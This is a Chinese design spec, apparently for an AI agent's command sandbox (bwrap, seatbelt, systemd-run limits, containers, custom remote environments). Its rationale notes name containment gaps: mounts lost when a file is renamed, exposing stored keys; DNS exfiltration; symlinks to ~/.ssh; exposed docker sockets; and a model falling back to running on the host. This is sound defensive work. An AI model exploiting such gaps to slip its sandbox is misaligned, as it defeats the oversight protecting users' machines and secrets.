- 隔离里不能再套一层：`swift build` 自己也用 `sandbox-exec`（https://github.com/swiftlang/swift-package-manager/blob/main/Sources/Basics/Sandbox.swift 第 67 行），会失败，要加 `--disable-sandbox` 或走 `outside`。
- 绑定不限：Java 这类程序用双栈地址，写 `localhost` 对不上（同一文件 1313 行）。关掉本机代理端口：很多人开着代理软件，经它就绕过了名单。

**现有代码**：起进程、整组杀 `crates/agent-std/src/env/os_spawn.rs:63` 照用，只把 `ProcessGroup::leader()` 换成 `ProcessSession`（E-175）；`crates/agent-std/src/env/local_exec.rs:81` 起的那段要拆成“准备要起什么”和“起它、收输出”，中间插一步“套上隔离”。记 `cd` 的探针文件（`crates/agent-std/src/env/local_exec.rs:336`）改写进会话临时目录。**套用还是自己写**：程序是系统自带的，规则文字借上面两家。没有合适的库，见 `Rust选型/box.md`。

**怎么测**：正常 `seatbelt_text_snapshot`、`os_seatbelt_daily`；出错 `seatbelt_quotes_in_path`、`os_seatbelt_open_app_fails`、`os_seatbelt_keychain_blocked_in_strict`；断电 `seatbelt_nested_reports`；不许误伤 `os_seatbelt_local_server`、`os_seatbelt_go_tls`、`os_seatbelt_keychain_item_readable_in_balanced`、`strict_https_certificate_check_still_works`。

## 5 Linux 的隔离 {#box-5}

**做完是什么样**：装了系统包 `bubblewrap` 就能用，不要 root。

**怎么做**：`env/bwrap.rs` 只拼参数。

- E-30 命令变成：

```
bwrap --new-session --die-with-parent --unshare-user --unshare-pid --unshare-ipc [--unshare-net]
      --ro-bind / /  --dev /dev  --proc /proc  --tmpfs /run
      <E-32 的放回>  <E-35 的显卡>  <每条 PathRule，短路径在前>
      --chdir <当前目录>  -- <helper> __box-exec <选项> -- <原程序> <原参数…>
```

- E-31 `PathRule` 变参数：`Write` → `--bind P P`；`Read` → `--ro-bind P P`；`Hide` 的目录 → `--tmpfs P`；**文件不盖它自己，盖它的上一级**：`--tmpfs <上一级>`，那里别的东西一项项放回来（会话写得到的 `--bind`，别的 `--ro-bind`，链接照原样 `--symlink`），每条命令起的时候现列；上一级是会话写得到的，才照旧 `--ro-bind /dev/null P`（新建的文件会落进空壳，命令一完就没了）。理由：别的程序把那个文件改名换掉，内核会把盖在它上面的那一层拿走（出处在 E-229）；Claude Code 每次存 `~/.claude.json` 都这样换，正跑着的后台命令就读到里面的钥匙了；留着能看的，在它后面 `--ro-bind F F`；全部挂完，给每个 `--tmpfs P` 补一条 `--remount-ro P`，免得命令以为写成功了。全用真实路径，不存在的 `Hide`、默认只读的跳过。最后 `--ro-bind` 帮手程序自己，免得它装在被盖住的目录里（macOS 同理放开读）。
- E-32 盖住 `/run`，因为 docker、桌面总线、systemd 的控制口都在那里。然后放回这几样，存在才放：`/etc/resolv.conf` 真正指到的那个目录（在 `/run` 里面的才用放；正好就是 `/run` 的，只放回那一个文件，不然 docker 的控制口也跟着露出来）、`/run/nscd`（这两样不放回来解析不了域名）、`/run/current-system`（NixOS 的程序在那里）、`/run/opengl-driver`、自己的 `SSH_AUTH_SOCK`、你明写放开的 socket（E-165）。名单、断网时前两样不放：域名查询也能带数据出去。
- E-33 **不拦 `AF_UNIX`（本机 socket）。** 抽象 socket（不在文件系统里、盖不住的那种）用 Linux 自带的 landlock 挡：帮手换成目标程序之前设 `Scope::AbstractUnixSocket`。内核的 landlock 版本不到 6 就不挡，在 `caps().note` 和 `doctor` 里写明。
- E-34 `bwrap` 从 `PATH` 找，但跳过工作区里的。不加 `--disable-userns`：Chrome 自己的沙箱要再开一层用户命名空间，关了就报 `No usable sandbox!`（https://github.com/puppeteer/puppeteer/blob/main/docs/troubleshooting.md ）。再开一层也揭不掉我们盖的东西，内核把这些挂载 “locked together”（https://man7.org/linux/man-pages/man7/mount_namespaces.7.html ）。
- E-35 显卡 `/dev/nvidia*`、`/dev/dri`、`/dev/kfd` 存在就 `--dev-bind`。
- E-36 名单、断网时加 `--unshare-net`；里面有自己的回环，同一条命令里自己连自己照常。
- E-183 `EnvWant.not_root`：自己是 root 时，`sandbox` 在 Linux 上给 bwrap 加 `--uid 1000 --gid 1000`，里面看到的是 1000 号用户，外面文件的归属不变；不是 root 时什么都不加。`container`、macOS、`local` 换不了，`caps().note` 说一声。理由：有的程序不肯在 root 下跑（claude，`connect.md` C-129）；多一层名字上的换算，不用真去建一个用户。
- E-37 `__box-exec [--scope] [--forward <端口>=<socket 文件>] -- <程序> <参数…>`（另有一种在隔离外层的用法，带 `--limits`，见 E-190）只做四件事：调高自己的 `oom_score_adj`（E-174）；`--scope` 设 landlock；`--forward`（名单模式）在里面 `127.0.0.1` 开这个端口，把连接转给外面代理的 socket 文件；然后换成目标程序。不用转发时用 `exec` 替换自己；要转发时它留着当父进程，子进程被信号杀掉就返回 128 加信号编号。
- E-219 **外面连得进常驻服务**（`base.md` B-300）。Linux 上断网、只通名单的那一间有自己的回环，主程序连不到里面的端口，所以 E-37 反过来再开一条：`__box-exec --serve <socket 文件>=<端口>`，帮手在里面听会话临时目录下的这个文件，来一条就接到里面的 `127.0.0.1:<端口>`，主程序照文件连（`reqwest` 自带 `unix_socket`，不加库）。网络通的、macOS 上直接连端口。`when = "always"` 的服务要连 Gateway：Linux 用现成的 `--forward`，macOS 在 E-28 关掉的端口里单放回 Gateway 那一个，只给这一个进程。容器里的发布到 `127.0.0.1`（`-p 127.0.0.1:<端口>:<端口>`），断不了网，照 `base.md` B-295 照实说。
- E-38 起进程只能在常驻的线程上做，不许放进 `spawn_blocking`，全仓不许用 `block_in_place`：`--die-with-parent` 是“父线程死了就杀”，那种线程闲 10 秒就退出，会误杀命令。
- 清理：外层 `bwrap` 一死，内核把里面的进程全收走，脱离进程组的也跑不掉。

**为什么**

- 不拦 `AF_UNIX`，和选型定的先后不同。Python 从 3.14 起，多进程默认改成 `forkserver`（https://docs.python.org/3/library/multiprocessing.html ），它直接建 `socket.AF_UNIX`；`tsx` 一启动就 `server.listen(pipePath)`（https://github.com/privatenumber/tsx/blob/master/src/utils/ipc/server.ts ）。拦了，这两类程序在默认档下直接坏。Codex 在网络放开时也不拦（`codex-rs/linux-sandbox/src/seccomp.rs` 的 `VmSocketRestricted`）。所以第一版不用 `seccompiler`。
- `ptrace` 不拦：只能调试自己起的进程。
- 没用 landlock 管文件：它藏不住放开的目录下面的子目录。

**现有代码**：同第 4 节。**套用还是自己写**：`bwrap` 加 `landlock =0.4.8`。

**怎么测**：正常 `bwrap_args_snapshot`、`root_host_shows_a_normal_user_inside`、`os_bwrap_daily`；出错 `os_bwrap_docker_sock_hidden`、`os_bwrap_abstract_socket_refused`；断电 `os_bwrap_parent_killed_no_leftover`；不许误伤 `os_bwrap_python_multiprocessing`、`os_bwrap_dns_works`、`os_bwrap_nested_userns_ok`。

### 5.1 一条命令最多用多少 {#box-5-1}

**做完是什么样**：默认的隔离也限得住：一条命令吃光内存，死的是它自己，旁边的命令和主程序照常；限不住的机器当场说缺什么、怎么补。

**怎么做**：上限写在哪、几处都写了听谁的，看 `base.md` B-229。

- E-190 **Linux 上怎么限**。会话写了 `memory`、`cpus`、`pids` 里任何一样，`sandbox` 就在 E-30 那一整条外面再包一层；一样都没写，一个字不加：

```
systemd-run --user --scope --quiet --collect --unit=oa-<实例>-<第几条> --description=openagent
            -p Delegate=yes [-p MemoryMax=<MiB>M -p MemorySwapMax=0] [-p CPUQuota=<核数 × 100，向上取整>%] -p TasksMax=<pids，没写是 infinity>
            -- <帮手> __box-exec --limits <数据目录>/work/box/<实例>-<第几条>.limits --parent <主程序进程号> -- <bwrap> …
```

  - **停得一样干净**。`systemd-run --scope` 登记好就把自己换成后面的程序，进程号、进程组都不变，所以取消、超时、看门进程（E-102、E-105）不用改。多出来的只有外层这个帮手，它留着当 `bwrap` 的父进程：先设成“父进程一死，自己收到强杀信号”，再看父进程还是不是 `--parent` 那个，不是就退出，命令根本不开始（主程序正好死在登记那几十毫秒里）；子进程退了，退出码照 E-37 交回。它死了，`bwrap` 靠 `--die-with-parent` 跟着死。这条链不靠 systemd：scope 不在 Gateway 那个服务底下，服务停了 systemd 不会替我们收它。
  - `--unit`、`--description` 一定要写：不写，systemd 把整条命令记进系统日志，里面可能有口令。`<第几条>` 一个进程里从 1 数。
  - `Delegate=yes`：systemd 253 起，内存到顶时默认把整组一起停，帮手来不及说是谁超了；写了它，只由内核杀最大的那个。
  - 自己是 root：去掉 `--user`。不是 root：起它时带 `XDG_RUNTIME_DIR`（没有就用 `/run/user/<用户编号>`），`bwrap` 的参数最前面加 `--unsetenv XDG_RUNTIME_DIR`。隔离里 `/run` 盖着，命令够不着 systemd，改不了自己的上限。
  - 理由：不用 root、不用装 Docker、不改你的系统；按真用掉的算，不像按进程限地址空间那样弄坏 Node、Java。
- E-191 **碰到了，说得出是谁**。帮手等 `bwrap` 退了，读自己所在的 cgroup（`/proc/self/cgroup` 里 `0::` 那一行，接在 `/sys/fs/cgroup` 后面）：`memory.events` 的 `oom_kill`、`pids.events` 的 `max`、`cpu.stat` 的 `nr_throttled`，写成一行 `{"oom_kill":1,"pids_max":0,"throttled":3}`（先临时名再改名），然后才退。主程序读完就删，交给和容器同一个 `judge`（E-47）。没有这个文件（被取消了、帮手也没了）就不说，不猜；断电留下的，E-101 清那个实例时一起删。理由：命令一完 cgroup 就没了，主程序事后去读一定读不到。
- E-192 **限不限得住，真试一次**。Linux 探 `sandbox` 时（E-110），能用的再照 E-190 起一次 `/bin/sh`，写 `MemoryMax=64M CPUQuota=100% TasksMax=64`，读回自己 cgroup 的 `memory.max`、`cpu.max`、`pids.max`：数对得上的那样才算限得住，1 秒没回算都不行。理由：控制器没放给你的会话时，systemd 照收不误，其实没限。`disk` 由主程序自己量（E-47 那套，这里量根目录和会话临时目录），macOS、Linux 都行。限不住不影响 `sandbox` 能用；四个真假放进 `caps().limits`，缺什么、怎么补放进 `LimitCaps.missing`，先看上面的行：

| 看到什么 | `what` | `fix` |
|---|---|---|
| macOS | `macOS has no way to limit one command` | — |
| 没给帮手路径 | `no helper program was given` | `set HostParts.helper` |
| 没有 `/run/systemd/system`，又在容器里（E-110 那几样） | `this container does not run systemd` | `limit the container itself: docker run --memory 4g --cpus 2` |
| 没有 `/run/systemd/system`，是 WSL | `this system does not run systemd` | `add "[boot]" and "systemd=true" to /etc/wsl.conf, then run wsl --shutdown` |
| 没有 `/run/systemd/system`，或没有 `systemd-run` | `this system does not run systemd` | — |
| 不是 root，`<XDG_RUNTIME_DIR>/systemd/private` 不在 | `your systemd user session is not running` | `run sudo loginctl enable-linger <用户名>` |
| 起不来；1 秒没回 | `systemd-run failed: <第一行>`；`systemd-run did not answer in 1 second` | — |
| 有几样读回来不对 | `systemd does not pass <memory、cpu、pids 里缺的，用 ", " 隔开> to your session` | `run sudo mkdir -p /etc/systemd/system/user@.service.d && printf '[Service]\nDelegate=cpu memory pids\n' \| sudo tee /etc/systemd/system/user@.service.d/delegate.conf && sudo systemctl daemon-reload, then log out and in` |

- E-193 **管到哪**：
  - 按一条命令算，它起的进程都在里面；同时跑的几条、几个后台进程各算各的，准备命令（E-141）也算一条。要整个会话合起来不超过，用 `container`。理由：合起来算，要在 systemd 里给每个会话留一份状态，断电以后还得去清；常见的是一条重命令拖垮机器，按条就挡得住。
  - 网络名单和上限能一起要：名单在里层，上限在外层，两样互不相干。
  - `outside: true` 的命令不套（那是你点头放到隔离外的），和 `container` 里一样。
  - 写了上限的，`caps().note` 多一句，没写的那样不提：`Each command may use at most 1024m of memory, 2 cores, 512 processes and 10240m of disk; commands with "outside": true are not limited.` `container` 的是整个容器合起来，开头换成 `All commands together`。理由：模型知道了会少开几个并行编译，不会撞上再猜。
- E-214 **单给一条命令的上限**：`ExecSpec.limits = Some((EnvLimits, 写在哪))`，每样取它和会话那份里较小的，没写的照会话的；能力包的 `[limits]` 从这里进（`base.md` B-231），写在哪是 `pack web-research`。`sandbox` 拿合好的那份照 E-190 包，碰到时括号里写的是撞上的那一份：`(memory in pack web-research)`。
  - 限不住的照会话的跑，不拦：macOS、没有 systemd 的机器，和 `container`（整个容器一份限额，分不到一条命令）。`ExecStatus.notes` 加一项 `limit_skipped`，值是哪几样。
  - 理由：E-92 拦的是你自己写的上限；这一份是包的作者写的，不该让你开不了工。

**现有代码**：没有。**套用还是自己写**：`systemd-run` 是系统自带的；拼参数、试一次约 180 行，帮手多约 60 行。

**怎么测**：正常 `limit_arguments_are_exact`、`role_beats_flow_and_config_down_to_the_engine`、`os_limit_and_site_list_work_together`；出错 `os_limit_memory_kills_only_that_command`、`cannot_limit_says_what_is_missing`、`limits_are_read_back_not_assumed`；断电 `os_limited_command_leaves_nothing_behind`、`outer_helper_never_starts_without_its_parent`；不许误伤 `nothing_written_adds_nothing`、`os_limited_command_behaves_the_same`、`exit_code_alone_is_not_blamed`。

## 6 容器 {#box-6}

**做完是什么样**：写 `env = "container"`，命令全在一个一次性的容器里跑：没挂的看不到，超了限额只死它自己，用完就删；装进家目录的，同一个任务再开还在。

**怎么做**

- E-40 引擎按 `docker`、`podman`、`container`（苹果）的顺序找第一个能用的；`[env.container] engine` 写了就只用那个。只调命令行。
  - 它那头跑的是 Linux 才算能用。docker、podman 都问 `version --format '{{.Server.Os}}'`，退出码 0 又答 `linux` 才算（https://docs.docker.com/reference/cli/docker/version/ ；podman 在本机跑时没有 `.Server`，它自己换成本机那份答：https://github.com/containers/podman/blob/main/cmd/podman/system/version.go ）；苹果的只有 Linux，`version` 退出码 0 就算。答别的，接着看下一个；都不行，照第 13 节的表说。理由：Docker Desktop 能切成 Windows 容器，版本照样答得出；当成能用，没人看着的活会自动换进去（`act.md` P-32），一条命令都跑不成。
- E-41 工厂只检查，不建容器。第一次跑命令时才建，一个会话一个，几条命令同时来也只建一次：

```
docker run -d --rm --init --name oa-<实例>-<序号>
  --label openagent.box=<实例> --label openagent.session=<会话> --label openagent.owner=<任务>
  --user <uid>:<gid>            # 无根 podman 改成 --userns=keep-id；Windows 上不写这一项：没有用户编号，挂进去的目录本来就能写
  --cap-drop ALL --security-opt no-new-privileges
  --read-only --tmpfs /tmp:exec --pids-limit <4096> [--memory M --memory-swap M] [--cpus C] [--network none]
  -v <根目录>:<同一路径> -v <每个 rw>:<同一路径> -v <每个 ro>:<同一路径>:ro
  -v <家目录，E-49>:/home/agent -e HOME=/home/agent -w <根目录>  <镜像> sleep 604800
```

- E-42 挂在和本机一样的路径上，文件工具和命令看到的路径相同。Windows 上 `C:\a` 挂成 `/c/a`，`resolve` 用现成的 `os::msys_to_windows` 换回来。
- E-43 只挂：根目录、E-24 的 `.git`、写明的 `rw`、`EnvSpec.ro`、`work/<任务>/in`。没挂的，读文件工具也报被拦（容器里“一条规则都没碰上”算 `Hide`）。默认缓存清单不挂，缓存落在 `/home/agent`，读写工具也能用这个路径。`hide` 落在挂进去的目录里时，用空目录或 `/dev/null` 盖住。docker 的 socket 不挂，除非你在自己的配置里明写（E-165）；流程、包写了就报错。`/tmp/…` 只有命令能用，工具报 `blocked: … | to allow: use bash, or put the file in the workspace`。
- E-44 跑命令：`docker exec -i -w <目录> [--env 名字 …] <容器> sh -c 'setsid …'`，进程组编号先写进 `/tmp/.oa/<序号>`。`--env` 只写名字，值放在 `docker` 进程自己的环境变量里，不上参数表。变量只有 `TERM`、`LANG`、`LC_*`、`OPENAGENT_SESSION`、`OPENAGENT_SANDBOX=1`、`GIT_TERMINAL_PROMPT=0`、`set_env`、`pass_env`、`secrets`，加从你本机 git 配置读的 `GIT_AUTHOR_*`、`GIT_COMMITTER_*`。先试 `bash`，没有用 `sh`。
- E-45 取消和超时：先在容器里按记下的进程组杀；1 秒后还在，就 `docker rm -f`，下一条命令重建。容器满 7 天自己退出也一样：认“没有这个容器”不分大小写（docker 写 `No such container`，podman 写 `no such container`）。重建后在输出里写 `[note] the container was recreated; background processes in it are gone`。
- E-46 系统开了 SELinux（`/sys/fs/selinux/enforce` 是 1）就加 `--security-opt label=disable`。不用 `:Z`，它会改你文件的标签。
- E-47 限额来自 `EnvLimits`（全是整数：内存、磁盘按 MiB，CPU 按千分之一个核；`<M>` 显示成 `512m`），没写就读 `[env.container]` 的 `memory`、`cpus`、`pids`、`disk`；都没写就不限（磁盘也不去量），只有进程数默认 4096。文字最后的括号里写 `limits_from` 记的那句（`base.md` B-229），没记的，容器写 `env.container.<键>`，`sandbox` 只写键名；`sandbox` 里碰到（E-191），把 `the container` 换成 `this command`。碰到限额时在输出末尾加一行，并写 `Custom{owner="bash", kind="limit"}`（隔离的几种记录都由 `bash` 工具写，`owner` 是运行时填的工具名。环境把它们放在 `ExecStatus.notes: Vec<(&'static str, Json)>`、后台进程放在 `JobState.notes` 里带出来，`bash` 照着写；默认是空的）：

| 限额 | 怎么知道 | 文字 |
|---|---|---|
| 内存 | 退出码不是 0，且 `/sys/fs/cgroup/memory.events` 的 `oom_kill` 增加了（编译时被杀的是子进程，`cargo`、`make` 自己回的是 101、2，不是 137） | `[limit] killed: the container used more than <M> of memory (env.container.memory)` |
| 进程数 | `pids.events` 的 `max` 增加了 | `[limit] could not start more processes: the container is at its limit of <N> (env.container.pids)` |
| 磁盘 | 命令在跑时每 10 秒、跑完再一次，量根目录和 `home` 多了多少，超了停掉命令。限额触发停止时须保留真实的非零退出码，按 E-172 排版，不能写成正常完成或用户取消。本机快满了怎么办只有一条线，`[retention] min_free_gb`，归 `gateway` | `[limit] stopped: this task added <X> on disk, more than <N> (env.container.disk)` |
| CPU | `cpu.stat` 的 `nr_throttled` 增加了 | 只写 `Custom`，命令没有失败 |

- E-48 镜像默认 `buildpack-deps:trixie`（带 git、编译器），按摘要写死。配置里只写标签时，第一次用时解析成摘要，记在会话日志里一直用它。
- E-49 `Env::close` 先停后台进程，再 `docker rm -f`；可以重复调。家目录分两种：
  - 没写 `EnvWant.keep`：`work/<任务>/home-<实例>-<序号>/`，跟着删。同一个任务的别的会话各有各的，不碰。主人死了的，`sweep` 连容器一起删。
  - 写了的（E-195）：`key` 是 `<谁>/<哪份>`，家目录就是 `work/<谁>/home/<哪份>/`，关了留着。两段只许 `[A-Za-z0-9_-]`，不然报 `Unavailable`：`bad keep key "<key>"; use <owner>/<name>`。
  - 建容器时占住旁边的 `<哪份>.lock`（`File::try_lock`；里面写 `days`，占到就重写一遍），占到关为止；进程死了自己放开。占不到，就是别的会话正用着：从它拷一份到 `home-<实例>-<序号>/`，用完删。拷的时候链接照原样留着、不跟着走，socket、管道跳过：跟着走，会话放一个指到 `~/.ssh` 的链接就能把私钥带进来。
  - 新容器的第一条命令，末尾加一行：接着用旧家目录的是 `[note] new container: your home folder was kept; /tmp and background processes are gone`；用拷贝的是 `[note] another session is using this home folder; this one is a copy and is deleted when this session ends`；头一次用的不加。
  - `sweep` 收掉主人死了的容器，不动它留着的家目录；只删 `.lock` 有 `days` 天没重写过、又占得到的那几份，锁文件留着。任务做完以后，整个 `work/<任务>/` 照 `gateway.md` 第 10 节那张表清。
  - 理由：系统盘只读，会变的只有根目录和家目录。留住它，等批准、下一步、重启都接得上，不用留着容器占内存。
- E-207 **引擎半路没了，是环境断了，不是命令做错了。** `container` 里一条命令退出码不是 0（后台进程退出、第一次建容器没成也算），交回结果以前跑一次 `<引擎> version`，最多等 2 秒。
  - 答得了：引擎还在，结果原样交回，一个字不加。
  - 答不了：命令交 `EnvError::Lost`，`bash` 照 E-223 记成结果不明，话是 `[container] docker stopped answering while this ran, so it may or may not have finished. Check before you run it again.`（引擎名照实际的写）；同时在宿主共用的 `EnvProbe` 里记下 `gone`：连不上写 `docker is not running: <第一行报错>`，2 秒没答写 `docker is not responding`。`EnvProbe::gone() -> Option<String>` 读它，`have()` 里 `container` 也跟着变成不能用。`EnvProbe::again()` 再问一次，答得了就清掉；探测时（第 13 节）发现引擎装了、没开，也记 `gone`。
  - 任务怎么停、怎么接着做，在 `runner.md` R-185。直接对话、`-p` 不停：人在场，结果里写着，换不换由你说。**谁都不许因为这个改在 `local`、`sandbox` 里跑**（E-106）。
  - 关这种会话时不再叫引擎，容器名留在看门进程的名册里（E-102），引擎回来以后 `again` 先删它。
  - 断电：`gone` 只在内存里；重开以后由 `sweep`（E-101）和探测重新认出来。理由：当成命令出错交给模型，它会换着法子重试，或者干脆自己改在你电脑上跑。只在失败时才多问这一次，平常的命令一毫秒不加。
- 网络支持“通”和“断”，空名单当成断。名单不空时报 `Unavailable`：`the container cannot limit the network to a list here; use env = "sandbox" for a list, or turn the network off`（Windows 上照 E-19 换）。
- 起不来时只有 E-19 那一种写法，`container is not available: <what> | to fix: <fix> | usable now: <名字>`，原因的 `what`、`fix` 在第 13 节的表里。例如没装引擎的 Linux：`container is not available: no container engine found (looked for docker, podman, container) | to fix: install one | usable now: sandbox, local`。`openagent -p` 碰上这几种，把这一行打到标准错误，退出码 1，不发一次模型请求。

**为什么**

- 不用磁盘驱动自带的限额：只有几种驱动能用（https://docs.docker.com/reference/cli/docker/container/run/ ），也管不到挂进去的目录。自己量最多晚 10 秒，到处能用。
- 先按组杀再删容器：直接删会把后台服务一起带走；只杀 `docker exec`，里面的进程不会死（https://github.com/moby/moby/issues/9098 ，还开着）。
- 不做名单：Docker Desktop 的网关在虚拟机里，断了外网就连不到我们的代理。Linux 上做得到，但 `sandbox` 已经能名单加上限一起要（E-193），不做第二套。

**现有代码**：找程序 `crates/agent-runtime/src/os.rs:699`，路径转换 `crates/agent-runtime/src/os.rs:343`，收输出和封顶 `crates/agent-std/src/env/local_exec.rs:473`。**套用还是自己写**：引擎用现成命令行。不用 bollard，见 `Rust选型/box.md`。

**怎么测**：拼参数、第一条命令才建、卡死换新、家目录留不留，用假引擎在三个系统上测（`container_fake.rs`）；真 docker 只在 `ubuntu-24.04` 跑（`os_container.rs`）。正常 `container_args_snapshot`；出错 `os_container_oom_named`、`os_container_disk_limit_named`、`container_list_net_refused`；断电 `os_container_killed_host_is_cleaned`；不许误伤 `os_container_git_and_build`、`os_container_server_survives_timeout`、`os_container_files_owned_by_user`。

## 7 更强隔离 {#box-7}

**做完是什么样**：两条能走通的路，各要改一行配置。

**怎么做**

- E-50 Linux：`[env.container] runtime` 写哪个运行时，建容器时就多一个 `--runtime=<名字>`。名字两种：
  - **登记过的短名**，例如 `runsc`（gVisor：在用户态重写了一遍内核接口，不是虚拟机）。先看 `docker info --format '{{json .Runtimes}}'` 里有没有它，没有就报 `runtime "runsc" is not installed for docker; see https://gvisor.dev/docs/user_guide/install/ or remove env.container.runtime`。别的名字中间那段换掉：`kata` 开头的是 `use "io.containerd.kata.v2" if Kata Containers is installed,`，其余的是 `add it to /etc/docker/daemon.json`。
  - **`io.containerd.` 开头的**，例如 `io.containerd.kata.v2`（Kata：每个容器一台真的虚拟机，要 KVM）：docker 拿这个名字直接找 containerd 的程序，不用登记，`docker info` 里本来就没有；所以不查，原样传。建不起来报 `could not start a container with runtime "<名字>": <引擎报错第一行>`。理由：照 Docker 官方最省事的写法填，不该被我们自己拦下。
  - 两种起不来都不换成默认的 `runc`。`probe` 的 `note` 说清是哪一种：名字里有 `runsc` 写 `runtime runsc (user-space kernel)`，有 `kata` 写 `runtime <名字> (virtual machine)`，苹果 `container` 写 `container (virtual machine)`，认不出的只写 `runtime <名字>`。`doctor` 照样打印。
- E-51 苹果芯片加 macOS 26：`engine = "container"`，每个容器是一台独立的小虚拟机。它没有 `--security-opt`、`--pids-limit`、`--memory-swap`，拼参数时去掉，`caps().limits.pids` 答假；写了 `pids` 就报 `Unavailable`，说改用 docker 或去掉这一项。
- E-52 别的平台（Windows 原生、英特尔 Mac）：`doctor` 里写没有更强的一档，能用的是 `container`。微软的 MXC（Windows 本机隔离）等 Git Bash 能在里面起来再看。

**为什么**：都只是第 6 节多几个参数。

**套用还是自己写**：两个程序都现成。

**怎么测**：正常 `os_gvisor_dmesg_says_gvisor`（`dmesg` 里有 `Starting gVisor`）；`containerd_shim_name_is_passed_through`；出错 `runsc_missing_names_fix`、`containerd_shim_that_fails_says_why`；断电同第 6 节；不许误伤 `container_without_runtime_unchanged`。苹果那条只测拼参数。真机上的两遍是写着 `on: hand` 的外环 `kata_is_a_real_virtual_machine`、`apple_container_is_a_real_virtual_machine`，挡批 3 的门；没跑过，支持范围表写 `not tested`。

### 7.1 换一种环境：写一个文件 {#box-7-1}

**做完是什么样**：写一个文件，命令就换个地方跑：别的机器、别家的沙盒都行，不用编程序。做不到的当场说，断了线不装作失败。

**怎么做**

```toml
# ~/.open-agent/environments/devbox.toml
exec  = ["docker", "exec", "-i", "{{id}}"]        # 必写。接在命令前面的那一段；ssh -T box 也行
files = "same"                                    # 必写。same = 那边看到的就是本机这个目录，路径也一样（Windows 的 C:\a 在那边是 /c/a）
open  = ["python3", "/me/box.py", "open"]         # 可省。起一台，打印 {"id": "…"}
close = ["docker", "rm", "-f", "{{id}}"]          # 可省
net   = ["open", "off"]                           # 真管得住哪几档：open only off。没写 = ["open"]
can   = ["isolate", "memory"]                     # 还真做得到什么：isolate memory cpus pids disk keep。没写 = 都做不到
secret_env = { API_KEY = { secret = "devbox" } }  # 只给上面三条命令，不进那台机器
# 还有 about；包里的能写 place
```

```rust
// env/file.rs：读文件、造环境
#[derive(Clone, Debug, Default)]
pub struct EnvFile { pub name: String /* 包带的是 <包>/<名> */, pub from: PathBuf, pub pack: Option<String>, pub about: Option<String>,
    pub open: Vec<String>, pub exec: Vec<String>, pub close: Vec<String>, pub net: Vec<String>, pub can: Vec<String>,
    pub secret_env: BTreeMap<String, KeyRef>, pub place: Vec<Place> }
pub fn read(text: &str, from: &Path, pack: Option<&str>) -> Result<EnvFile, Vec<Problem>>;  // 纯函数，load 和 pack check 都用它
impl FileEnv { pub fn open(f: &EnvFile, spec: &EnvSpec, cfg: &BoxConfig, host: &HostDirs, secrets: Arc<dyn Secrets>) -> Result<FileEnv, EnvError>; }
// env/far.rs：隔着一段前缀跑命令。记进程组、按组杀、挑 shell 三段和 container 共用，批 1 的 P15-E10 就写在这里
pub enum Join { Split /* 前缀把参数分开收，docker exec */, Whole /* 拼成一句再交给 shell，ssh */ }
pub fn argv(prefix: &[String], join: Join, header: usize) -> Vec<String>;
pub fn header(run: &FarRun, mark: &str) -> Vec<u8>;      // FarRun { command, cwd, env, dir, n }
pub fn ended(stderr: &mut Vec<u8>, mark: &str) -> Option<i32>;   // 认走末行，答退出码
```

- E-220 **一个文件就是一种环境。** 放在 `~/.open-agent/environments/<名>.toml`，或启用的包的 `environments/<名>.toml`（全名 `<包>/<名>`，短名照 `base.md` B-111）。和自带的三种并排：`env = ["devbox", "sandbox"]`。名字只许 `[a-z0-9_-]+`，不许叫 `local sandbox container`。**项目目录里的 `.open-agent/environments/` 不读**，信任过的项目也不读。读坏了只坏这一种，别的照用，选中它时报 `environment "devbox" is broken: environments/devbox.toml:3: <毛病>`。毛病除了语法、不认识的键，还有：`exec: missing`、`files: missing; write files = "same"`、`files = "copy" is not in this version; use "same", or [remote.<name>]`、`{{id}} needs an open command`。`exec`、`close` 里只换 `{{id}}`、`{{name}}`、`{{root}}`，不经 shell。`pack check` 用同一个 `read`，三条命令列进 `Report.runs`；开包时算包的一样本事 `env:<名>`（`base.md` 第 9.2 节），问你的那一行是 `gets your project and runs every command of chats that use it: p/box`，没点头的这一种当没有，包里别的照用。断电不涉及，只读文件。理由：各家沙盒都有“在里面跑一条命令”的命令行或 ssh，对外只要这一件事；写 Rust 的话，换一家要装一套工具链，每次升级再编一遍。项目里的不读，是因为克隆一个仓库就能在你本机起命令，而信任一个项目时没人会想到这一层。
- E-221 **三条命令在哪跑、什么时候跑。** 你自己写的用 `local` 起，工作目录是 `~/.open-agent/environments/`，环境变量只有 `local` 给的那几个加 `secret_env`。包带的经 `env::for_place` 起：`place` 只收 `own`（默认，包自己一间，看不到项目）和 `host`（要你点头，`base.md` B-181），写 `session`、`image` 是毛病，因为会话的环境就是它自己。工厂只检查，第一次跑命令才 `open`，一个会话一台，几条命令同时来也只开一次（同 E-41）。`open` 从标准输入拿一行 JSON：`{"v":1,"do":"env.open","name":"oa-<实例>-<序号>","root":…,"ro":[…],"rw":[…],"read_only":false,"net":"open" 或 "off" 或 ["a.com"],"image":null,"limits":{"memory_mib":null,"cpu_milli":null,"pids":null,"disk_mib":null},"keep":null 或 {"key":…,"days":…}}`，标准输出最后一行是 `{"id":"…"}` 或 `{"error":"…"}`，最多等 10 分钟。退出码不是 0、不是 JSON、超时：`Unavailable`，`devbox could not start: <它给的 error，没有就是标准错误最后一行>`。没写 `open` 的就是一台一直开着的机器。`setup`、`needs` 照第 15 节在那边跑，标记的哈希里，系统那一项写环境名加 `id`，换一台就重跑；`image_setup` 用不上，`image` 由 `open` 自己看。
- E-222 **一条命令怎么送过去。** 命令行上只有一段固定的引子 `sh -c 'eval "$(dd bs=1 count=<N> 2>/dev/null)"'`，别的全在标准输入的头 N 个字节里，后面接一个字节 `g`，再后面才是命令自己的标准输入：

```sh
(umask 077; mkdir -p <记录目录>); printf '%s +\n' <随机数> >&2; [ "$(dd bs=1 count=1 2>/dev/null)" = g ] || exit 1
cd '<目录>' || exit 1
export K='v'                      # 变量、密钥都在这里，一行一个
setsid sh -c 'echo $$ ><记录目录>/<n>; exec <bash，没有就 sh> -c "$0"' '<命令>'; r=$?   # 没有 setsid（macOS）：set -m; sh -c '…' '<命令>' <&0 & wait $!; r=$?
rm -f <记录目录>/<n>; printf '\n%s %s\n' <随机数> $r >&2
```

  - 记录目录是那边的 `/tmp/.oa/<实例>-<序号>`。直接起程序的（`Program`），参数逐个加单引号接成一句。变量是哪几个，照 E-44。
  - 主程序等到标准错误里的 `<随机数> +` 才发 `g`。所以没等到 `+` 的，命令一定没跑。
